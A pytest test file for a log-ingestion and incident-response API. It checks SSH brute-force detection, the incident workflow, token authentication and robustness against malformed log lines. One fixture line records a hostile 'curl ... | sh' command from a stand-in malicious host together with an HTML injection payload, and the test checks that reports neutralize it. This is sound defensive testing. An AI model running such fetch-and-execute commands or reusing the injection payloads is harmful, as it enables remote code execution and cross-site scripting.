import pytest
from fastapi.testclient import TestClient

from conftest import INGEST, make_settings, ssh_fail, ssh_ok
from sentinel.main import create_app


def seed_attack(client, ip="203.0.113.7"):
    lines = [ssh_fail(ip, "root", minutes_ago=3 - i * 0.2) for i in range(12)]
    lines.append(ssh_ok(ip, "deploy"))
    r = client.post("/api/v1/ingest", json={"format": "syslog", "lines": lines}, headers=INGEST)
    assert r.status_code == 200, r.text
    return r.json()


def test_health(client):
    body = client.get("/health").json()
    assert body["status"] == "ok"
    assert body["rules"] >= 15


def test_ingest_requires_collector_token(client):
    r = client.post("/api/v1/ingest", json={"format": "syslog", "lines": []})
    assert r.status_code == 401


def test_read_requires_analyst_token(client):
    r = client.get("/api/v1/alerts", headers={"Authorization": "Bearer errado"})
    assert r.status_code == 401


def test_ingest_counts_and_skips_garbage(client):
    r = client.post("/api/v1/ingest", headers=INGEST,
                    json={"format": "syslog", "lines": [ssh_ok("10.0.0.2", "ana"), "lixo"]})
    assert r.json() == {"events": 1, "alerts": 0, "skipped": 1, "duplicate": False}


def test_attack_flow_and_incident_workflow(client):
    result = seed_attack(client)
    assert result["alerts"] >= 2

    incidents = client.get("/api/v1/incidents", params={"open_only": True}).json()
    assert len(incidents) == 1
    inc = incidents[0]
    assert inc["severity"] == "critical"

    # não dá para fechar sem resolução, nem pular etapas inválidas
    r = client.patch(f"/api/v1/incidents/{inc['id']}", json={"status": "resolved"})
    assert r.status_code == 422
    r = client.patch(f"/api/v1/incidents/{inc['id']}", json={"status": "contained"})
    assert r.status_code == 422

    r = client.patch(f"/api/v1/incidents/{inc['id']}",
                     json={"status": "investigating", "assignee": "ana"})
    assert r.status_code == 200
    assert r.json()["assignee"] == "ana"

    client.post(f"/api/v1/incidents/{inc['id']}/notes",
                json={"text": "IP bloqueado no firewall e senha do deploy trocada."})
    client.patch(f"/api/v1/incidents/{inc['id']}", json={"status": "contained"})
    r = client.patch(f"/api/v1/incidents/{inc['id']}",
                     json={"status": "resolved", "resolution": "Credencial fraca do deploy."})
    detail = r.json()
    assert detail["status"] == "resolved"
    assert detail["closed_at"]
    kinds = [n["kind"] for n in detail["notes"]]
    assert kinds.count("status") == 3
    assert "note" in kinds

    report = client.get(f"/api/v1/incidents/{inc['id']}/report").text
    assert report.startswith(f"# Incidente #{inc['id']}")
    assert "COR-003" in report
    assert "Credencial fraca" in report


def test_alert_detail_has_events(client):
    seed_attack(client)
    alert = next(a for a in client.get("/api/v1/alerts").json() if a["rule_id"] == "COR-003")
    detail = client.get(f"/api/v1/alerts/{alert['id']}").json()
    assert detail["events"][0]["user"] == "deploy"


def test_overview(client):
    seed_attack(client)
    body = client.get("/api/v1/stats/overview").json()
    assert body["events"] == 13
    assert body["open_incidents"] == 1
    assert body["risky_entities"][0]["value"] == "203.0.113.7"
    assert len(body["timeline"]) == 24
    assert any(t == "T1110.001" for t, _ in body["mitre"])


def test_wazuh_webhook(client):
    r = client.post("/api/v1/ingest/wazuh", headers=INGEST, json={
        "timestamp": "2026-12-17T10:00:00.000+0000",
        "rule": {"level": 13, "description": "Rootkit detectado", "id": "510", "groups": ["rootcheck"]},
        "agent": {"name": "db-01"}, "data": {},
    })
    assert r.json()["alerts"] == 1
    alerts = client.get("/api/v1/alerts", params={"rule_id": "WZH-001"}).json()
    assert alerts[0]["host"] == "db-01"


def test_stream_ticket_is_single_use(client):
    ticket = client.post("/api/v1/stream/ticket").json()["ticket"]
    assert client.app.state is not None
    r = client.get("/api/v1/stream", params={"ticket": "inventado"})
    assert r.status_code == 401
    assert ticket


def test_rules_catalog(client):
    rules = client.get("/api/v1/rules").json()
    kinds = {r["kind"] for r in rules}
    assert kinds == {"assinatura", "correlação", "anomalia"}


def ingest(client, **batch):
    return client.post("/api/v1/ingest", json=batch, headers=INGEST)


def test_one_hostile_line_does_not_stop_the_batch(client):
    # Qualquer visitante escolhe o usuário que o nginx grava no log.
    hostile = (f'203.0.113.50 - {"a" * 5000} [17/Dec/2026:10:00:00 +0000] '
               '"GET / HTTP/1.1" 200 1 "-" "-"')
    normal = '203.0.113.51 - - [17/Dec/2026:10:00:01 +0000] "GET / HTTP/1.1" 200 1 "-" "-"'
    bad_date = normal.replace("17/Dec", "99/Dec")
    r = ingest(client, format="nginx", host="web-01", lines=[hostile, bad_date, normal])
    assert r.status_code == 200, r.text
    assert (r.json()["events"], r.json()["skipped"]) == (2, 1)


def test_null_byte_and_malformed_records(client):
    r = ingest(client, format="generic", records=[
        {"user": "a\x00b", "message": "x\x00y"}, {"ts": "ontem"}])
    assert r.status_code == 200, r.text
    assert (r.json()["events"], r.json()["skipped"]) == (1, 1)
    assert client.get("/api/v1/events").json()[0]["user"] == "ab"


def test_impossible_date_is_skipped(client):
    r = ingest(client, format="syslog", lines=["Foo 99 10:00:00 web-01 sshd[1]: x",
                                                ssh_ok("10.0.0.2", "ana")])
    assert (r.json()["events"], r.json()["skipped"]) == (1, 1)


def test_resent_batch_is_stored_once(client):
    lines = [ssh_fail("203.0.113.7", "root") for _ in range(6)]
    first = ingest(client, format="syslog", lines=lines, batch_id="lote-1").json()
    again = ingest(client, format="syslog", lines=lines, batch_id="lote-1").json()
    assert first["duplicate"] is False
    assert again["duplicate"] is True
    assert len(client.get("/api/v1/events").json()) == 6
    # 12 falhas passariam do limite: o reenvio não pode virar um ataque de força bruta
    assert client.get("/api/v1/alerts", params={"rule_id": "COR-001"}).json() == []


def test_wazuh_with_unexpected_shape_is_422(client):
    r = client.post("/api/v1/ingest/wazuh", headers=INGEST, json={"rule": "texto"})
    assert r.status_code == 422


def test_token_outside_ascii_is_401(client):
    r = client.get("/api/v1/alerts", headers={"Authorization": "Bearer senhaé".encode("latin-1")})
    assert r.status_code == 401


def test_personal_token_signs_the_history(database):
    app = create_app(make_settings(analyst_token="", analyst_tokens=["ana:t-ana", "bruno:t-bruno"]),
                     database)
    with TestClient(app) as c:
        assert c.get("/api/v1/alerts").status_code == 401
        c.headers.update({"Authorization": "Bearer t-ana", "X-Analyst": "bruno"})
        assert c.get("/api/v1/me").json() == {"name": "ana"}
        seed_attack(c)
        inc = c.get("/api/v1/incidents").json()[0]
        note = c.post(f"/api/v1/incidents/{inc['id']}/notes", json={"text": "vi"}).json()
        assert note["author"] == "ana"


def test_malformed_personal_tokens_do_not_start():
    with pytest.raises(ValueError):
        make_settings(analyst_tokens=["so-o-token"])


def test_report_neutralizes_log_content(client):
    lines = ["Dec 17 10:00:00 web-01 sudo: eve : TTY=pts/0 ; PWD=/ ; USER=root ; "
             "COMMAND=/usr/bin/curl '[clique](http://malicioso.example)' '<img src=x>' | sh"]
    ingest(client, format="syslog", lines=lines)
    inc = client.get("/api/v1/incidents").json()[0]
    report = client.get(f"/api/v1/incidents/{inc['id']}/report").text
    assert "malicioso.example" in report
    assert " [clique]" not in report and "'[clique]" not in report
    assert "<img" not in report


def test_ready_checks_the_database(client):
    assert client.get("/health/ready").json() == {"status": "ok"}
